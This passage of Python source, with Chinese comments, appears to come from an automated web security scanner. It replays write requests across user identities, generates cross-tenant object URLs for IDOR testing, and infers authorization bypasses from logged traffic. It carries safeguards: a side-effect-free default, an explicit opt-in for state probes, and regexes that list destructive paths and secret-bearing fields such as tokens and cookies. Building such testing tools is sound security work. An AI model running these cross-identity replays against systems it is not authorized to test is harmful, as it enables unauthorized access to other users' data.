    for name, raw_val in _SINGLE_BYPASS_HEADER_PROBES:
        val = path if raw_val == "{path}" else raw_val
        out.append((name, val))
    return out


def _infer_readback_url(task, endpoint):
    explicit_urls, _from_rb = contracts.resolve_explicit_readback_urls(task, endpoint)
    if explicit_urls:
        return tools.normalize_url(explicit_urls[0])
    parts = urllib.parse.urlsplit(tools.normalize_url(endpoint or ""))
    path = parts.path.rstrip("/")
    if "/" in path.lstrip("/"):
        parent = path.rsplit("/", 1)[0]
        if parent and parent != path:
            return urllib.parse.urlunsplit((parts.scheme, parts.netloc, parent, "", ""))
    return None


def _state_title(task, reason, status, after_body, identity):
    """安全标题构造：不假定响应一定是 JSON dict。"""
    parsed = _safe_json_loads(after_body)
    owner = None
    if isinstance(parsed, dict):
        for key in ("owner", "owner_id", "user_id", "created_by", "account"):
            val = parsed.get(key)
            if isinstance(val, str) and val.strip():
                owner = val.strip()
                break
    ep = task.get("endpoint")
    if owner and identity and owner == identity:
        return f"{ep}：{identity} 既是记录属主又能自执行动作（{reason}）"[:220]
    if owner:
        return f"{ep}：{identity or '?'} 改动了属主为 {owner} 的记录（{reason}）"[:220]
    return f"{ep}：动作返回 {status} 后触发状态/不变量异常（{reason}）"[:220]


# 原语 1：多身份 / 匿名 / 伪造或旧令牌对照重放
_LOW_PRIV_ROLE_ENUMS = frozenset({
    "user", "guest", "anonymous", "member", "free", "basic",
    "default", "standard", "normal", "regular", "viewer", "reader", "public",
})

_L0_OWNERSHIP_CACHE: dict[str, tuple[tuple[int, int] | None, ownership.OwnershipIndex]] = {}
_L0_OWNERSHIP_CACHE_LOCK = threading.Lock()


def _load_l0_ownership_index(rundir):
    """缓存加载当前 rundir 的 L0 集合归属表与 resource_graph 测试自建属主绑定。"""
    if not rundir or not isinstance(rundir, str):
        return ownership.OwnershipIndex()
    try:
        rd = os.path.abspath(rundir)
    except Exception:                                             # noqa: BLE001
        rd = str(rundir)
    path = os.path.join(rd, "l0_ids.json")
    rg_path = os.path.join(rd, state.FILES["resource_graph"])
    def _file_sig(p):
        try:
            st = os.stat(p)
            return (int(st.st_mtime_ns), int(st.st_size))
        except OSError:
            return None
    sig_ids = _file_sig(path)
    sig_rg = _file_sig(rg_path)
    sig = (sig_ids, sig_rg)
    with _L0_OWNERSHIP_CACHE_LOCK:
        cached = _L0_OWNERSHIP_CACHE.get(rd)
        if cached is not None and cached[0] == sig:
            return cached[1]
    idx = ownership.OwnershipIndex()
    if sig_ids is not None:
        try:
            with open(path, encoding="utf-8") as fh:
                payload = json.load(fh)
            idx = ownership.build_ownership_index_from_l0_ids(payload)
        except Exception:                                         # noqa: BLE001
            idx = ownership.OwnershipIndex()
    if sig_rg is not None:
        try:
            with open(rg_path, encoding="utf-8") as fh:
                rg_payload = json.load(fh)
            bindings = rg_payload.get("live_bindings") if isinstance(rg_payload, dict) else None
            if isinstance(bindings, list):
                obs_by_col: dict[str, list[dict]] = {}
                for b in bindings:
                    if not isinstance(b, dict):
                        continue
                    if b.get("created_by_test") is not True:
                        continue
                    oid = str(b.get("object_id") or "").strip()
                    owner = str(b.get("owner_identity") or "").strip()
                    if not oid or not owner:
                        continue
                    ep_u = str(b.get("endpoint") or "").strip()
                    col_path = contracts.url_path(ep_u) if ep_u else f"/{str(b.get('resource') or '').strip()}"
                    if not col_path or col_path == "/":
                        continue
                    obs_by_col.setdefault(col_path, []).append({
                        "id": oid,
                        "owner": owner,
                        "ref": str(b.get("source_ref") or "resource_graph.json"),
                    })
                if obs_by_col:
                    extra_idx = ownership.build_ownership_index_from_records([
                        {
                            "collection_url": col,
                            "collection_scope": col,
                            "resource_type": "object",
                            "records": recs,
                        }
                        for col, recs in obs_by_col.items()
                    ])
                    merged_by_id = dict(idx)
                    merged_by_id.update(extra_idx)
                    merged_scoped = dict(getattr(idx, "by_scoped_id", {}) or {})
                    merged_scoped.update(getattr(extra_idx, "by_scoped_id", {}) or {})
                    idx = ownership.OwnershipIndex(merged_by_id, merged_scoped)
        except Exception:                                         # noqa: BLE001
            pass
    with _L0_OWNERSHIP_CACHE_LOCK:
        _L0_OWNERSHIP_CACHE[rd] = (sig, idx)
    return idx


def write_authz_replay_enabled() -> bool:
    """回滚开关：FX_WRITE_AUTHZ_REPLAY=0 时关闭受控写方法越权判定扩展，回退旧只读边界路径。"""
    return os.environ.get("FX_WRITE_AUTHZ_REPLAY", "1").strip() != "0"


def _ownership_index_for_runtime(runtime):
    if not ownership.scoped_ownership_enabled():
        return ownership.OwnershipIndex()
    rt = runtime if isinstance(runtime, dict) else {}
    idx = rt.get("ownership_index")
    if isinstance(idx, dict):
        return idx
    rundir = rt.get("rundir")
    return _load_l0_ownership_index(rundir) if rundir else ownership.OwnershipIndex()


def _owner_matches_actor(owner_val, actor_id):
    ov = str(owner_val or "").strip().lower()
    aid = str(actor_id or "").strip().lower()
    if not ov or not aid:
        return False
    if ov == aid:
        return True
    for sep in (":", "/", "@"):
        if ov.endswith(sep + aid):
            return True
    return False


def _identity_matches_owner(owner_val, iid, ident_rec):
    if _owner_matches_actor(owner_val, iid):
        return True
    if not isinstance(ident_rec, dict):
        return False
    aliases = set()
    for key in ("identity_id", "username", "name", "email", "account", "user"):
        val = ident_rec.get(key)
        if isinstance(val, (str, int)) and not isinstance(val, bool) and str(val).strip():
            aliases.add(str(val).strip().lower())
    for container_key in ("claims", "echo"):
        obj = ident_rec.get(container_key)
        if isinstance(obj, dict):
            for key in ("sub", "user", "username", "email", "id", "uid", "user_id",
                        "account", "identity_id", "name"):
                val = obj.get(key)
                if isinstance(val, (str, int)) and not isinstance(val, bool) and str(val).strip():
                    aliases.add(str(val).strip().lower())
    sess = ident_rec.get("session")
    if isinstance(sess, dict):
        echo = sess.get("claims_echo")
        if isinstance(echo, dict):
            for key in ("sub", "user", "username", "email", "id", "uid", "user_id",
                        "account", "identity_id", "name"):
                val = echo.get(key)
                if isinstance(val, (str, int)) and not isinstance(val, bool) and str(val).strip():
                    aliases.add(str(val).strip().lower())
    owner = str(owner_val or "").strip().lower()
    if not owner:
        return False
    if owner in aliases:
        return True
    return any(_owner_matches_actor(owner, alias) for alias in aliases)


def _find_identity_for_owner(owner_val, auth_ctx, origin):
    if not owner_val or not isinstance(auth_ctx, dict):
        return None
    for item in auth_ctx.get("identities") or ():
        if not isinstance(item, dict):
            continue
        iid = str(item.get("identity_id") or "").strip()
        if not iid or iid == "anonymous":
            continue
        item_origin = contracts.url_origin(str(item.get("origin") or auth_ctx.get("origin") or ""))
        if origin and item_origin and item_origin != origin:
            continue
        if _identity_matches_owner(owner_val, iid, item):
            return iid
    return None


def _scoped_entries_for_scope(ownership_index, scope):
    scoped = ownership._scoped_map_of(ownership_index) if isinstance(ownership_index, dict) else {}
    out = []
    target_scope = ownership._norm_path(scope)
    if not target_scope:
        return out
    for key, entry in scoped.items():
        if not isinstance(key, (tuple, list)) or len(key) != 2 or not isinstance(entry, dict):
            continue
        k_scope, k_oid = ownership._norm_path(key[0]), ownership._clean_str(key[1])
        if k_scope != target_scope or not k_oid:
            continue
        owner, team, public = "", "", False
        for obs in entry.get("observations") or ():
            if not isinstance(obs, dict):
                continue
            if obs.get("owner") and not owner:
                owner = str(obs.get("owner")).strip()
            if obs.get("team") and not team:
                team = str(obs.get("team")).strip()
            if obs.get("public") is True:
                public = True
        out.append({"oid": k_oid, "owner": owner, "team": team, "public": public})
    return out


def _cross_identity_candidate_urls(endpoint_url, ownership_index=None, *, current_actor="", limit=6):
    """为含路径中间段/末段对象 ID 或 {id} 占位符的端点生成跨身份候选 URL（保持同源与尾部动作段）。"""
    if not isinstance(endpoint_url, str) or not endpoint_url:
        return []
    try:
        sp = urllib.parse.urlsplit(tools.normalize_url(endpoint_url))
    except Exception:                                             # noqa: BLE001
        return []
    origin = contracts.url_origin(endpoint_url)
    if not origin:
        return []
    segs = [s for s in (sp.path or "/").split("/") if s]
    if not segs:
        return []
    out: list[str] = []
    seen: set[str] = {urllib.parse.urlunsplit((sp.scheme, sp.netloc, sp.path or "/", sp.query, ""))}
    max_n = max(1, min(12, int(limit or 6)))

    def _add(idx, new_seg):
        if len(out) >= max_n:
            return
        new_segs = list(segs)
        new_segs[idx] = new_seg
        cand = urllib.parse.urlunsplit((sp.scheme, sp.netloc, "/" + "/".join(new_segs), sp.query, ""))
        if (contracts.url_origin(cand) != origin or cand in seen
                or contracts.has_ambiguous_url_syntax(cand)):
            return
        seen.add(cand)
        out.append(cand)

    def _preferred_ids(scope, current_id=""):
        rows = _scoped_entries_for_scope(ownership_index, scope)
        if not rows:
            return []
        other_actor, unknown_owner, same_actor = [], [], []
        for row in rows:
            if row["oid"] == current_id:
                continue
            if current_actor and row.get("owner"):
                if _owner_matches_actor(row["owner"], current_actor):
                    same_actor.append(row)
                else:
                    other_actor.append(row)
            elif current_actor and not row.get("owner"):
                unknown_owner.append(row)
            else:
                other_actor.append(row)
        ordered = other_actor + unknown_owner + same_actor
        if current_actor:
            ordered.sort(key=lambda r: (
                0 if r.get("owner") and not _owner_matches_actor(r["owner"], current_actor) else 1,
                0 if r.get("owner") and r.get("team") else 1,
            ))
        return ordered

    for idx, seg in enumerate(segs):
        if contracts.is_template_segment(seg):
            scope = "/" + "/".join(segs[:idx]) if idx > 0 else "/"
            for row in _preferred_ids(scope)[:max_n]:
                _add(idx, row["oid"])
            if len(out) >= max_n:
                return out
    for idx, seg in enumerate(segs):
        try:
            dec = urllib.parse.unquote(seg)
        except Exception:                                         # noqa: BLE001
            dec = seg
        if not contracts.looks_like_object_id(dec):
            continue
        scope = "/" + "/".join(segs[:idx]) if idx > 0 else "/"
        for row in _preferred_ids(scope, current_id=dec)[:max_n]:
            _add(idx, row["oid"])
        if len(out) >= max_n:
            break
    return out


def _write_readback_candidates(task, endpoint, runtime, ownership_index=None):
    """写后属主读回候选：显式声明 → 对象详情（截取至 ID 段，兼容路径中间段 ID）→ 父集合 → L0 展示页。"""
    ep = tools.normalize_url(endpoint or "")
    ep_origin = contracts.url_origin(ep)
    if not ep or not ep_origin:
        return []
    out: list[str] = []
    seen: set[str] = set()

    def _add(raw_u):
        if not isinstance(raw_u, str) or not raw_u.strip():
            return
        try:
            nu = tools.normalize_url(raw_u.strip().split("#", 1)[0])
        except Exception:                                         # noqa: BLE001
            return
        if not nu or contracts.url_origin(nu) != ep_origin or contracts.has_placeholders(nu):
            return
        if contracts.has_ambiguous_url_syntax(nu):
            return
        if nu not in seen:
            seen.add(nu)
            out.append(nu)

    explicit_urls, _from_rb = contracts.resolve_explicit_readback_urls(task, ep)
    for u in explicit_urls:
        _add(u)
    try:
        ep_sp = urllib.parse.urlsplit(ep)
    except ValueError:
        ep_sp = None
    if ep_sp is not None:
        raw_segs = [s for s in (ep_sp.path or "/").split("/") if s]
        id_positions = contracts.id_positions(ep_sp.path or "/")
        if id_positions:
            last_id = id_positions[-1]
            detail_path = "/" + "/".join(raw_segs[:last_id + 1])
            if detail_path and detail_path != "/":
                _add(urllib.parse.urlunsplit((ep_sp.scheme, ep_sp.netloc, detail_path, "", "")))
            if last_id > 0:
                parent_path = "/" + "/".join(raw_segs[:last_id])
                _add(urllib.parse.urlunsplit((ep_sp.scheme, ep_sp.netloc, parent_path, "", "")))
        _add(urllib.parse.urlunsplit((ep_sp.scheme, ep_sp.netloc, ep_sp.path or "/", "", "")))
        inferred = _infer_readback_url(task, ep)
        if inferred:
            _add(inferred)
        try:
            for u in discover_readback_candidates(task, ep, runtime=runtime):
                _add(u)
                if len(out) >= 8:
                    break
        except Exception:                                         # noqa: BLE001
            pass
    return out[:8]


_WRITE_REPLAY_FORBIDDEN_PATH_RE = re.compile(
    r"(?:^|/)(?:delete|remove|revoke|logout|signout|destroy|drop|purge|truncate|"
    r"deactivate|disable|reset|restore|shutdown|reboot|approve|reject|settle|"
    r"release|pay|transfer|refund|withdraw)(?:/|$)",
    re.I,
)
_WRITE_PROBE_UNSAFE_FIELD_RE = re.compile(
    r"(?:pass(?:wd|word)?|pwd|secret|token|csrf|xsrf|nonce|auth|jwt|session|"
    r"cookie|api[_-]?key|private[_-]?key|role|is_admin|admin|privilege|permission|"
    r"owner|tenant|team)",
    re.I,
)


def _write_replay_is_destructive(method, endpoint):
    m = str(method or "").upper()
    if m == "DELETE":
        return True
    try:
        path = urllib.parse.unquote(contracts.url_path(endpoint))
    except Exception:                                             # noqa: BLE001
        path = str(endpoint or "")
    return bool(_DESTRUCTIVE_ACTION_PATH_RE.search(path) or _WRITE_REPLAY_FORBIDDEN_PATH_RE.search(path))


def _norm_write_boundary_url(url):
    try:
        sp = urllib.parse.urlsplit(tools.normalize_url(str(url or "")))
        q = urllib.parse.urlencode(sorted(urllib.parse.parse_qsl(sp.query, keep_blank_values=True)), doseq=True)
        return urllib.parse.urlunsplit((sp.scheme.lower(), sp.netloc.lower(), sp.path or "/", q, ""))
    except Exception:                                             # noqa: BLE001
        return ""


def _find_l0_write_identity_boundary(rundir, method, endpoint):
    """消费 L0/导入流量日志中已观测到的同端点跨身份 401/403 vs 2xx 边界（零新增写请求）。"""
    if not rundir or not isinstance(rundir, str):
        return None
    logs_dir = os.path.join(rundir, "logs")
    if not os.path.isdir(logs_dir):
        return None
    target_method = str(method or "").upper()
    target_url = _norm_write_boundary_url(endpoint)
    if not target_method or not target_url:
        return None
    allowed: dict[str, dict] = {}
    denied: dict[str, dict] = {}
    try:
        names = sorted(os.listdir(logs_dir))
    except OSError:
        return None
    for fn in names:
        if not (fn.startswith("l0-") and fn.endswith(".jsonl")):
            continue
        p = os.path.join(logs_dir, fn)
        try:
            with open(p, encoding="utf-8", errors="replace") as fh:
                for lineno, raw in enumerate(fh, 1):
                    if not raw.strip() or target_method not in raw:
                        continue
                    try:
                        rec = json.loads(raw)
                    except (ValueError, TypeError):
                        continue
                    if not isinstance(rec, dict) or rec.get("event") != "tool_call":
                        continue
                    if rec.get("tool") not in (None, "http_request"):
                        continue
                    args = rec.get("args")
                    if isinstance(args, str):
                        try:
                            args = json.loads(args)
                        except (ValueError, TypeError):
                            args = {}
                    args = args if isinstance(args, dict) else {}
                    m = str(rec.get("method") or args.get("method") or "GET").upper()
                    if m != target_method:
                        continue
                    u_raw = rec.get("url") or args.get("url") or ""
                    if _norm_write_boundary_url(u_raw) != target_url:
                        continue
                    rh_raw = rec.get("result_head")
                    if isinstance(rh_raw, str):
                        try:
                            rh = json.loads(rh_raw)
                        except (ValueError, TypeError):
                            rh = {}
                    elif isinstance(rh_raw, dict):
                        rh = rh_raw
                    else:
                        rh = {}
                    if not isinstance(rh, dict):
                        rh = {}
                    st = rh.get("status")
                    if not isinstance(st, int) or isinstance(st, bool):
                        st = rec.get("status")
                    if not isinstance(st, int) or isinstance(st, bool):
                        continue
                    if st not in (200, 201, 202, 204, 401, 403):
                        continue
                    ident = str(
                        rec.get("observed_by") or rec.get("identity_used")
                        or rh.get("identity_used") or rec.get("identity") or "anonymous"
                    ).strip() or "anonymous"
                    body = rh.get("body")
                    if not isinstance(body, str) or not body:
                        body = rh.get("body_head") if isinstance(rh.get("body_head"), str) else ""
                    if not body and isinstance(rec.get("evidence_body"), str):
                        body = rec["evidence_body"]
                    ct = str(rh.get("content_type") or rec.get("content_type") or "").strip()
                    info = {
                        "identity": ident,
                        "status": st,
                        "body": (body or "")[:8192],
                        "content_type": ct,
                        "evidence_ref": state.normalize_evidence_ref(rundir, p, lineno),
                        "line": lineno,
                        "log_path": p,
                    }
                    if 200 <= st < 300:
                        prev = allowed.get(ident)
                        if prev is None or (prev["status"] != 200 and info["status"] == 200):
                            allowed[ident] = info
                    elif st in (401, 403):
                        prev = denied.get(ident)
                        if prev is None or prev["status"] not in (401, 403):
                            denied[ident] = info
        except OSError:
            continue
    best = None
    for a_id, a_info in allowed.items():
        for d_id, d_info in denied.items():
            if a_id == d_id:
                continue
            score = (1 if a_info["status"] == 200 else 0, 1 if a_info.get("body") else 0)
            if best is None or score > best[0]:
                best = (score, a_id, a_info, d_id, d_info)
    if best is None:
        return None
    _score, a_id, a_info, d_id, d_info = best
    return {
        "function": "observed_boundary",
        "allowed_identity": a_id,
        "allowed_status": a_info["status"],
        "allowed_body": a_info["body"],
        "allowed_content_type": a_info["content_type"],
        "allowed_evidence_ref": a_info["evidence_ref"],
        "denied_identity": d_id,
        "denied_status": d_info["status"],
        "denied_body": d_info["body"],
        "denied_evidence_ref": d_info["evidence_ref"],
        "method": target_method,
        "url": endpoint,
        "write_probe": {
            "mode": "observed_boundary",
            "allowed_identity": a_id,
            "allowed_status": a_info["status"],
            "denied_identity": d_id,
            "denied_status": d_info["status"],
            "allowed_evidence_ref": a_info["evidence_ref"],
            "denied_evidence_ref": d_info["evidence_ref"],
        },
    }


def _select_write_replay_actors(task, runtime, *, endpoint, ownership_index):
    """选择跨租户写重放主体与属主读回主体（仅在已挂载同源会话内选择，冲突身份跳过）。"""
    ep_origin = contracts.url_origin(endpoint)
    auth_ctx = runtime.get("auth_context") if isinstance(runtime.get("auth_context"), dict) else {}
    task_auth = runtime.get("task_auth") if isinstance(runtime.get("task_auth"), dict) else {}
    sessions = dict(task_auth.get("sessions")) if isinstance(task_auth.get("sessions"), dict) else {}
    if ep_origin and isinstance(auth_ctx, dict):
        if not any(k != "anonymous" for k in sessions):
            for iid, item, hdrs_m, cookies_m in _iter_materialised_origin_identities(
                auth_ctx, ep_origin, check_sess_origin=False
            ):
                if hdrs_m or cookies_m:
                    sessions[iid] = {
                        "origin": ep_origin, "headers": hdrs_m, "cookies": cookies_m,
                        "pin_session": False, "login": item.get("login") or {},
                    }
    non_anon = [k for k in sessions if k != "anonymous"]
    if not non_anon:
        return {"error": "write_identity_unavailable", "sessions": sessions}
    clean = [
        iid for iid in non_anon
        if not _actor_dict(iid, runtime, origin=ep_origin).get("conflicts")
    ]
    if not clean:
        return {"error": "write_identity_claims_conflict", "sessions": sessions}
    owner_entry = ownership.lookup_ownership_for_url(ownership_index, endpoint) if isinstance(ownership_index, dict) else None
    owner_val = ""
    owner_team = ""
    if isinstance(owner_entry, dict):
        for obs in owner_entry.get("observations") or ():
            if not isinstance(obs, dict) or obs.get("public") is True:
                continue
            if obs.get("owner"):
                owner_val = str(obs.get("owner")).strip()
                owner_team = str(obs.get("team") or "").strip().lower()
                break
    owner_id = _find_identity_for_owner(owner_val, auth_ctx, ep_origin)
    prov = task.get("l0_provenance") if isinstance(task.get("l0_provenance"), dict) else {}
    obs_by = str(prov.get("observed_by") or "").strip()
    obs_team = str(prov.get("source_identity_team") or "").strip().lower()
    raw_fixed = task.get("identity_id")
    fixed = raw_fixed.strip() if isinstance(raw_fixed, str) and raw_fixed.strip() else ""
    if task.get("pin_session") and not fixed:
        tid = str(task_auth.get("identity_id") or "").strip()
        if tid and tid != "anonymous":
            fixed = tid
    try:
        import slot_asserts as _sa
        admin_roles = set(_sa._ADMIN_ROLES)
    except Exception:                                             # noqa: BLE001
        admin_roles = {"admin", "superadmin", "root", "administrator"}

    def _team(iid):
        return str(_actor_dict(iid, runtime, origin=ep_origin).get("team") or "").strip().lower()

    def _role(iid):
        return str(_actor_dict(iid, runtime, origin=ep_origin).get("role") or "").strip().lower()

    if fixed:
        if fixed not in sessions:
            return {"error": "fixed_identity_unavailable", "sessions": sessions}
        if fixed not in clean:
            return {"error": "write_identity_claims_conflict", "sessions": sessions}
        picked_id = fixed
    else:
        low = [iid for iid in clean if _role(iid) not in admin_roles] or clean
        candidates = [iid for iid in low if iid != owner_id] or [iid for iid in clean if iid != owner_id] or low
        target_team = owner_team or obs_team
        cross = [
            iid for iid in candidates
            if target_team and _team(iid) and _team(iid) != target_team
        ]
        cross_other = [iid for iid in cross if iid != obs_by] or cross
        other_than_obs = [iid for iid in candidates if iid != obs_by]
        picked_id = (cross_other or other_than_obs or candidates)[0]
    reader_id = owner_id if owner_id and owner_id in sessions else None
    if not reader_id:
        orig_id = str(task_auth.get("identity_id") or "").strip()
        for cand in (obs_by, orig_id):
            if cand and cand in sessions and cand != "anonymous" and cand != picked_id:
                reader_id = cand
                break
    if not reader_id:
        reader_id = next((iid for iid in clean if iid != picked_id), None)
    if not reader_id:
        return {
            "error": "write_owner_readback_identity_unavailable",
            "picked_id": picked_id,
            "sessions": sessions,
        }
    return {
        "picked_id": picked_id,
        "reader_id": reader_id,
        "owner_value": owner_val,
        "owner_identity": owner_id,
        "reference_identity": obs_by if obs_by in sessions else "",
        "sessions": sessions,
        "origin": ep_origin,
    }


def _write_readback_value_from_before(field_name, ptype, before_pages, marker):
    """按参数类型生成非破坏性写探针值；数值型优先在属主读回基线值上做 +1 扰动。"""
    pt = str(ptype or "").strip().lower()
    before_val = None
    for page in (before_pages or {}).values():
        try:
            obj = json.loads(page.get("body") or "")
        except (TypeError, ValueError):
            continue
        if isinstance(obj, dict) and field_name in obj:
            before_val = obj.get(field_name)
            break
    if pt == "integer":
        if isinstance(before_val, int) and not isinstance(before_val, bool):
            return before_val + 1
        return 1
    if pt == "number":
        if isinstance(before_val, (int, float)) and not isinstance(before_val, bool):
            return before_val + 1
        return 1
    if pt == "boolean":
        if isinstance(before_val, bool):
            return not before_val
        return True
    if pt == "array":
        base = list(before_val) if isinstance(before_val, list) else []
        return base + [marker]
    if pt == "object":
        base = dict(before_val) if isinstance(before_val, dict) else {}
        base["note"] = marker
        return base
    return marker


def _write_probe_payload(task, target_field, target_value, *, json_mode=True):
    rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
    if json_mode and target_field:
        structured, _ptr = _structured_write_payload(rc, target_field, target_value)
        if structured is not None:
            return structured
    form_defaults = rc.get("form_defaults") if isinstance(rc.get("form_defaults"), dict) else {}
    param_types = rc.get("param_types") if isinstance(rc.get("param_types"), dict) else {}
    file_fields = set(contracts.sanitize_param_names(rc.get("file_fields") or ()))
    body_params = contracts.sanitize_param_names(rc.get("body_params") or ())
    if not body_params and form_defaults:
        body_params = contracts.sanitize_param_names(list(form_defaults.keys()))
    payload = {}
    for fld in body_params:
        if fld in file_fields or fld == target_field:
            continue
        if json_mode:
            payload[fld] = contracts.typed_default_value(
                fld, param_types=param_types, form_defaults=form_defaults,
                as_json=True, fallback="parallax_probe",
            )
        else:
            payload[fld] = contracts.typed_default_value(
                fld, param_types=param_types, form_defaults=form_defaults,
                as_json=False, fallback="parallax_probe",
            )
    if target_field:
        payload[target_field] = target_value
    return payload


def _write_contract_json_mode(task):
    rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
    ct = str(rc.get("content_type") or "").lower()
    if "json" in ct:
        return True
    if ct and ("form" in ct or "multipart" in ct):
        return False
    if rc.get("json_like") is True and not (rc.get("form_page") or task.get("form_page")):
        return True
    return False



def _resolve_replay_kind(attack: str) -> str:
    atk = str(attack or "").strip().lower()
    if atk in ("idor", "unauth_access", "func_authz", "auth_bypass", "jwt_alg_none", "stale_session"):
        return atk
    if evidence_assert.is_implemented(atk):
        return atk
    return evidence_assert.infer_kind({"title": atk})


def _run_write_authz_replay(task, attempts, runtime, *, attempts_out=None):
    """受控写方法（POST/PUT/PATCH/DELETE）越权判定：
    - 默认无副作用档：仅消费 L0/导入流量已观测到的跨身份 401/403 vs 2xx 边界，或发送零副作用空校验预检；
    - 显式 --allow-state-probe 授权档：对非破坏性写端点执行跨租户重放 + 属主读回前后快照比对。
    """
    attack = str(task.get("attack") or "").strip().lower()
    kind = _resolve_replay_kind(attack)
    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "GET").upper()
    rundir = runtime.get("rundir")
    req_fn = runtime["request_fn"]
    iso_fn = runtime["isolated_request_fn"]
    audit_fn = runtime["audit_fn"]
    mk_att = runtime["harness_attempt_fn"]
    attach_att = runtime["attach_audit_fn"]
    task_auth = runtime.get("task_auth") if isinstance(runtime.get("task_auth"), dict) else None
    ownership_index = _ownership_index_for_runtime(runtime)
    allow_state_probe = resolve_state_probe_allowed(runtime.get("allow_state_probe"))
    if not endpoint or method not in contracts.WRITE_METHODS:
        return None

    def _record_skip(code, why, *, actor_id="anonymous", source="write_authz_probe_skipped"):
        att = mk_att(
            task, method, endpoint, None, None, "", False, why,
            source=source, identity_used=actor_id,
        )
        if isinstance(att, dict):
            att.update(
                assert_error=str(code), assert_tier=None, assert_terminal=False,
                assert_passed=False, assert_supported=False, assert_state="not_evaluated",
                assert_reason=str(why),
                write_probe={"mode": "skipped", "reason_code": str(code), "reason": str(why)},
            )
            att["evidence_ref"] = ""
            att["evidence_refs"] = []
        _append_attempt(att, attempts_out)
        return None

    def _append_plain_attempt(status_code, body_text, actor_id, reason,
                              *, req_body=None, ref="", refs=None,
                              method_used=None, url_used=None,
                              source="write_authz_probe", tier=evidence_assert.TIER_EXPLAINED,
                              extra=None, log_path="", audit_line=0):
        m_used = str(method_used or method).upper()
        u_used = str(url_used or endpoint)
        att = mk_att(task, m_used, u_used, req_body, status_code, body_text or "",
                     False, reason, source=source, identity_used=actor_id)
        if isinstance(att, dict):
            att["assert_tier"] = tier
            att["assert_supported"] = tier != evidence_assert.TIER_UNIMPLEMENTED
            att["assert_passed"] = False
            att["assert_terminal"] = True
            att["assert_reason"] = reason
            att["identity_used"] = actor_id
            if isinstance(extra, dict):
                att.update(extra)
            clean_refs = [r for r in (refs or ([ref] if ref else [])) if isinstance(r, str) and r.strip()]
            if clean_refs:
                attach_att(att, ev_ref=clean_refs[0], ev_refs=clean_refs,
                           log_path=log_path, audit_line=audit_line)
            else:
                att["evidence_ref"] = ""
                att["evidence_refs"] = []
        _append_attempt(att, attempts_out)
        return None

    def _finish_verdict(verdict, *, actor_id, method_used, url_used, req_body, body_text,
                        status_for_att, refs, ref_log_path="", ref_audit_line=0,
                        source="write_authz_probe", extra_fields=None, finding_endpoint=None):
        passed = bool(verdict.get("passed"))
        reason = str(verdict.get("reason") or "")
        supported = bool(verdict.get("supported"))
        att = mk_att(
            task, method_used, url_used, req_body, status_for_att, body_text or "",
            bool(passed and supported), reason, source=source, identity_used=actor_id,
        )
        if isinstance(att, dict):
            att["identity_used"] = actor_id
            att.update(_verdict_attempt_fields(verdict))
            if isinstance(extra_fields, dict):
                att.update(extra_fields)
            attach_att(att, ev_ref=(refs[0] if refs else ""), ev_refs=list(refs or []),
                       log_path=ref_log_path, audit_line=ref_audit_line)
        if passed and supported:
            return _commit_confirmed_finding(
                task, [att], attempts_out, attack=attack,
                endpoint=finding_endpoint or url_used, method=method_used,
                title=f"{attack}：{finding_endpoint or url_used}（{reason[:80]}）",
                model_evidence=body_text or "",
                request={"method": method_used, "url": url_used, "body": req_body},
                response_short=body_text or "", evidence_ref=(refs[0] if refs else ""),
                evidence_refs=list(refs or []), source=source, reason=reason,
                verdict=verdict, extra_fields=extra_fields,
            )
        if (verdict.get("tier") == evidence_assert.TIER_T2 and _emit_t2_enabled()
                and bool(task.get("task_id"))):
            fnd = _t2_finding_for(
                task, verdict, attack=attack, endpoint=finding_endpoint or url_used,
                method=method_used, reason=reason,
                evidence_ref=(refs[0] if refs else ""), evidence_refs=list(refs or []),
                body=body_text or "", request_body=req_body, source=source,
            )
            if not _is_valid_finding(fnd):
                if isinstance(att, dict):
                    att["assert_error"] = "invalid_t2_finding"
                    att["assert_tier"] = None
                    att["assert_state"] = "not_evaluated"
                    _append_attempt(att, attempts_out)
                return None
            if isinstance(extra_fields, dict):
                if isinstance(extra_fields.get("write_probe"), dict):
                    fnd["write_probe"] = dict(extra_fields["write_probe"])
                    if isinstance(att, dict):
                        att["write_probe"] = dict(extra_fields["write_probe"])
                if isinstance(extra_fields.get("snapshots"), dict):
                    fnd["snapshots"] = dict(extra_fields["snapshots"])
            if isinstance(att, dict):
                _project_assert_fields(att, fnd)
            _append_attempt(att, attempts_out)
            return fnd
        _append_attempt(att, attempts_out)
        return None

    # 1. 默认无副作用档：先消费 L0/导入流量已观测到的跨身份边界
    if not allow_state_probe:
        observed = _find_l0_write_identity_boundary(rundir, method, endpoint)
        if isinstance(observed, dict):
            allowed_id = str(observed.get("allowed_identity") or "anonymous")
            allowed_st = observed.get("allowed_status")
            body_txt = observed.get("allowed_body") or ""
            headers = {"Content-Type": observed.get("allowed_content_type") or "application/json"}
            resp_obj = types.SimpleNamespace(
                status_code=allowed_st, text=body_txt, headers=headers,
                identity_used=allowed_id,
            )
            wp_meta = dict(observed.get("write_probe") or {})
            ctx = _build_ctx(
                task, actor_id=allowed_id, req_method=method, req_url=endpoint,
                req_body=None, resp=resp_obj,
                baseline={
                    "actor": observed.get("denied_identity") or "anonymous",
                    "url": endpoint, "method": method,
                    "status": observed.get("denied_status"),
                    "headers": {}, "body": observed.get("denied_body") or "",
                },
                contrast={
                    "actor": allowed_id, "url": endpoint, "method": method,
                    "status": allowed_st, "headers": _lower_headers(headers), "body": body_txt,
                },
                runtime=runtime,
                extra={"ownership": ownership_index, "write_probe": wp_meta},
            )
            verdict = evidence_assert.assess_evidence(
                kind, body_txt, json.dumps({"method": method, "url": endpoint}),
                allowed_st, "", context=ctx,
                proposition={"principal": allowed_id, "action": method, "resource": endpoint},
            )
            verdict = _pin_task_resource(verdict, endpoint)
            refs = [
                r for r in dict.fromkeys((
                    observed.get("allowed_evidence_ref"),
                    observed.get("denied_evidence_ref"),
                )) if isinstance(r, str) and r
            ]
            if verdict.get("tier") in (evidence_assert.TIER_T2, evidence_assert.TIER_T3):
                return _finish_verdict(
                    verdict, actor_id=allowed_id, method_used=method, url_used=endpoint,
                    req_body=None, body_text=body_txt,
                    status_for_att=allowed_st, refs=refs,
                    source="harness:multi_actor_replay:observed_write_boundary",
                    extra_fields={"write_probe": wp_meta},
                )
            return _append_plain_attempt(
                allowed_st, body_txt, allowed_id,
                str(verdict.get("reason") or "已消费 L0 观测边界但未形成越权结论"),
                ref=(refs[0] if refs else ""), refs=refs,
